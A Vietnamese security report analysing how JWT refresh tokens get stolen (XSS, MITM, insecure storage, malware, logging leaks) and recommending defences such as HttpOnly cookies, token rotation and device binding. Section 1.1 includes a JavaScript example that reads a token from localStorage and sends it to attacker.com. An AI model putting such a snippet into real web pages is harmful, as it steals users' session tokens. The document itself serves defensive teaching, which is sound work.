BÁO CÁO PHÂN TÍCH BẢO MẬT REFRESH TOKEN TRONG HỆ THỐNG XÁC THỰC JWT
1. Giới thiệu

Trong các hệ thống tài chính, ngân hàng và thương mại điện tử hiện đại, JWT (JSON Web Token) là một trong những cơ chế xác thực phổ biến nhất. Thông thường hệ thống sử dụng hai loại token:

Access Token: thời gian sống ngắn, dùng để truy cập tài nguyên.
Refresh Token: thời gian sống dài hơn, dùng để cấp mới Access Token khi Access Token hết hạn.

Cơ chế này giúp cải thiện trải nghiệm người dùng vì không phải đăng nhập lại thường xuyên. Tuy nhiên, Refresh Token lại trở thành mục tiêu tấn công có giá trị rất cao. Nếu bị đánh cắp, kẻ tấn công có thể liên tục tạo Access Token mới và duy trì quyền truy cập vào tài khoản trong thời gian dài.

Do đó, việc bảo vệ Refresh Token là một yêu cầu bảo mật cực kỳ quan trọng đối với mọi hệ thống sản phẩm thực tế.

PHẦN 1 - PHÂN TÍCH LOGIC
1. Các kịch bản Refresh Token bị đánh cắp hoặc lạm dụng
   1.1 Tấn công Cross-Site Scripting (XSS)

XSS xảy ra khi ứng dụng cho phép chèn và thực thi JavaScript độc hại trên trình duyệt người dùng.

Ví dụ:

Người dùng truy cập một trang chứa mã JavaScript độc hại:

const token = localStorage.getItem("refreshToken");
fetch("https://attacker.com/steal", {
method: "POST",
body: token
});

Nếu Refresh Token được lưu trong LocalStorage hoặc SessionStorage thì kẻ tấn công có thể dễ dàng đánh cắp token.

Sau khi lấy được Refresh Token, hacker có thể gửi yêu cầu đến API refresh token để liên tục tạo Access Token mới.

1.2 Tấn công Man-In-The-Middle (MITM)

MITM xảy ra khi kẻ tấn công chặn được luồng dữ liệu giữa client và server.

Nguyên nhân thường gặp:

Sử dụng HTTP thay vì HTTPS.
Wi-Fi công cộng không an toàn.
Chứng chỉ SSL/TLS bị cấu hình sai.

Trong trường hợp Refresh Token được truyền qua kết nối không mã hóa, hacker có thể đọc được toàn bộ token và sử dụng lại trên thiết bị của mình.

1.3 Lưu trữ Refresh Token không an toàn trên Client

Nhiều ứng dụng web hiện nay lưu Refresh Token trong:

LocalStorage
SessionStorage

Các cơ chế này dễ dàng bị truy cập bởi JavaScript.

Ngoài ra trên thiết bị di động:

Token có thể bị lưu trong file hệ thống.
Thiết bị root/jailbreak có thể làm lộ token.

Nếu thiết bị bị mất hoặc bị nhiễm mã độc, Refresh Token có thể bị đánh cắp.

1.4 Malware hoặc Trojan

Máy tính hoặc điện thoại của người dùng có thể bị nhiễm phần mềm độc hại.

Malware có khả năng:

Đọc LocalStorage.
Đọc cookie.
Đọc bộ nhớ ứng dụng.
Chụp màn hình hoặc keylogger.

Điều này khiến Refresh Token bị lộ mà người dùng hoàn toàn không nhận biết được.

1.5 Rò rỉ từ phía Server

Nếu hệ thống ghi log không đúng cách:

logger.info("Refresh Token: {}", token);

hoặc backup database bị lộ, Refresh Token có thể bị đánh cắp trực tiếp từ phía máy chủ.

2. Hậu quả khi Refresh Token bị lộ

Refresh Token có thời gian sống dài hơn Access Token nên mức độ nguy hiểm lớn hơn rất nhiều.

Khi kẻ tấn công sở hữu Refresh Token:

2.1 Tạo Access Token vô hạn

Kẻ tấn công có thể:

Gửi Refresh Token đến API refresh.
Nhận Access Token mới.
Tiếp tục truy cập hệ thống.

Quá trình này có thể lặp lại liên tục.

2.2 Chiếm quyền tài khoản

Trong hệ thống ngân hàng:

Xem số dư tài khoản.
Xem lịch sử giao dịch.
Thay đổi thông tin cá nhân.
Thực hiện giao dịch trái phép.
2.3 Duy trì truy cập dài hạn

Nếu Refresh Token có thời hạn:

7 ngày
30 ngày
90 ngày

thì hacker có thể duy trì truy cập trong toàn bộ khoảng thời gian đó.

2.4 Khó phát hiện

Khác với việc đoán mật khẩu nhiều lần, việc sử dụng Refresh Token hợp lệ trông giống hệt hành vi của người dùng thật.

Do đó hệ thống rất khó phát hiện nếu không có cơ chế giám sát nâng cao.

3. Đánh giá cơ chế Revoke Token hiện tại

Trong các bài học cơ bản, cơ chế thu hồi thường được triển khai như sau:

deleteByToken(refreshToken);

Khi logout:

Token hiện tại bị xóa khỏi database.
Các token khác vẫn tồn tại.
Ưu điểm
Đơn giản.
Dễ triển khai.
Phù hợp cho ứng dụng nhỏ.
Hạn chế
Hạn chế 1: Không xử lý đa thiết bị

Người dùng đăng nhập:

Điện thoại
Laptop
Tablet

Logout trên điện thoại chỉ xóa một token.

Các token còn lại vẫn hoạt động.

Hạn chế 2: Không chống được token bị đánh cắp

Ví dụ:

Bước 1:

Hacker đánh cắp Refresh Token RT1.

Bước 2:

Hacker sử dụng RT1 để đổi lấy RT2.

Bước 3:

Người dùng phát hiện bất thường và revoke RT1.

Kết quả:

RT1 bị xóa nhưng RT2 vẫn hợp lệ.

Hacker tiếp tục duy trì quyền truy cập.

Hạn chế 3: Không phát hiện hành vi bất thường

Hệ thống không kiểm tra:

IP thay đổi bất thường.
Thiết bị mới.
Quốc gia khác thường.
Tần suất refresh bất thường.

Do đó nhiều cuộc tấn công có thể diễn ra mà không bị phát hiện.

4. Đề xuất chiến lược bảo vệ nâng cao
   4.1 Lưu Refresh Token trong HTTP-Only SameSite Cookie

Thay vì LocalStorage:

❌ Không an toàn

localStorage.setItem("refreshToken", token);

Nên sử dụng:

Set-Cookie:
refreshToken=xxx;
HttpOnly;
Secure;
SameSite=Strict

Lợi ích:

JavaScript không thể đọc token.
Giảm nguy cơ XSS đánh cắp token.
Chỉ gửi qua HTTPS.

Đây là giải pháp được khuyến nghị trong hầu hết hệ thống sản phẩm hiện đại.

4.2 Bắt buộc HTTPS/TLS

Toàn bộ giao tiếp phải sử dụng HTTPS.

Lợi ích:

Mã hóa dữ liệu truyền tải.
Ngăn chặn MITM.
Bảo vệ Access Token và Refresh Token.

Cần:

TLS 1.2 hoặc TLS 1.3.
HSTS.
Chứng chỉ hợp lệ.
4.3 Rotating Refresh Token

Đây là giải pháp quan trọng nhất.

Nguyên tắc:

Mỗi lần Refresh Token được sử dụng:

Tạo Access Token mới.
Tạo Refresh Token mới.
Vô hiệu hóa Refresh Token cũ.

Ví dụ:

RT1 → đổi token

Hệ thống sinh:
AT2 + RT2

RT1 bị vô hiệu hóa

Nếu hacker sử dụng lại RT1:

RT1 đã bị thu hồi

Hệ thống phát hiện ngay có dấu hiệu đánh cắp token.

Ưu điểm:

Giảm mạnh khả năng lạm dụng token bị lộ.
Cho phép phát hiện token replay attack.
4.4 Device Binding

Mỗi Refresh Token được gắn với:

Device ID
User Agent

Ví dụ:

User A
Device: iPhone 15
Refresh Token: RT123

Nếu token được sử dụng từ thiết bị khác:

Android Samsung

hệ thống có thể:

Từ chối yêu cầu.
Yêu cầu đăng nhập lại.
Gửi cảnh báo bảo mật.
4.5 Phát hiện hành vi bất thường

Theo dõi:

Địa chỉ IP.
Quốc gia.
Thiết bị.
Thời gian truy cập.

Ví dụ:

09:00 - Hà Nội
09:05 - Moscow

Hệ thống có thể:

Khóa phiên.
Yêu cầu xác thực lại.
Gửi email cảnh báo.
4.6 Thu hồi toàn bộ phiên

Cho phép người dùng:

"Đăng xuất khỏi tất cả thiết bị"

Khi thực hiện:

Xóa toàn bộ Refresh Token của tài khoản.
Vô hiệu hóa tất cả phiên hiện tại.

Đây là biện pháp rất quan trọng khi nghi ngờ tài khoản bị xâm nhập.

4.7 Giảm thời gian sống Refresh Token

Không nên để:

90 ngày
180 ngày

Nên giới hạn:

7 ngày
14 ngày
30 ngày

tùy mức độ nhạy cảm của hệ thống.

Hệ thống ngân hàng nên sử dụng thời gian ngắn hơn các mạng xã hội hoặc diễn đàn.

KẾT LUẬN

Refresh Token là thành phần quan trọng giúp duy trì trải nghiệm người dùng nhưng cũng là mục tiêu có giá trị cao đối với kẻ tấn công. Các hình thức tấn công phổ biến bao gồm XSS, MITM, lưu trữ không an toàn, malware và rò rỉ dữ liệu từ phía máy chủ. Khi Refresh Token bị đánh cắp, hacker có thể liên tục tạo Access Token mới và duy trì quyền truy cập trái phép trong thời gian dài.

Cơ chế Revoke Token cơ bản chỉ xóa một token đơn lẻ là chưa đủ trong môi trường sản phẩm thực tế. Để xây dựng hệ thống xác thực an toàn cho lĩnh vực tài chính ngân hàng, cần kết hợp nhiều lớp bảo vệ như HTTP-Only SameSite Cookies, HTTPS/TLS, Rotating Refresh Token, Device Binding, phát hiện hành vi bất thường, hỗ trợ logout toàn bộ thiết bị và quản lý vòng đời token chặt chẽ.

Sự kết hợp của các biện pháp trên sẽ giúp giảm thiểu tối đa rủi ro khi Refresh Token bị lộ, đồng thời vẫn duy trì được trải nghiệm sử dụng thuận tiện và an toàn cho người dùng.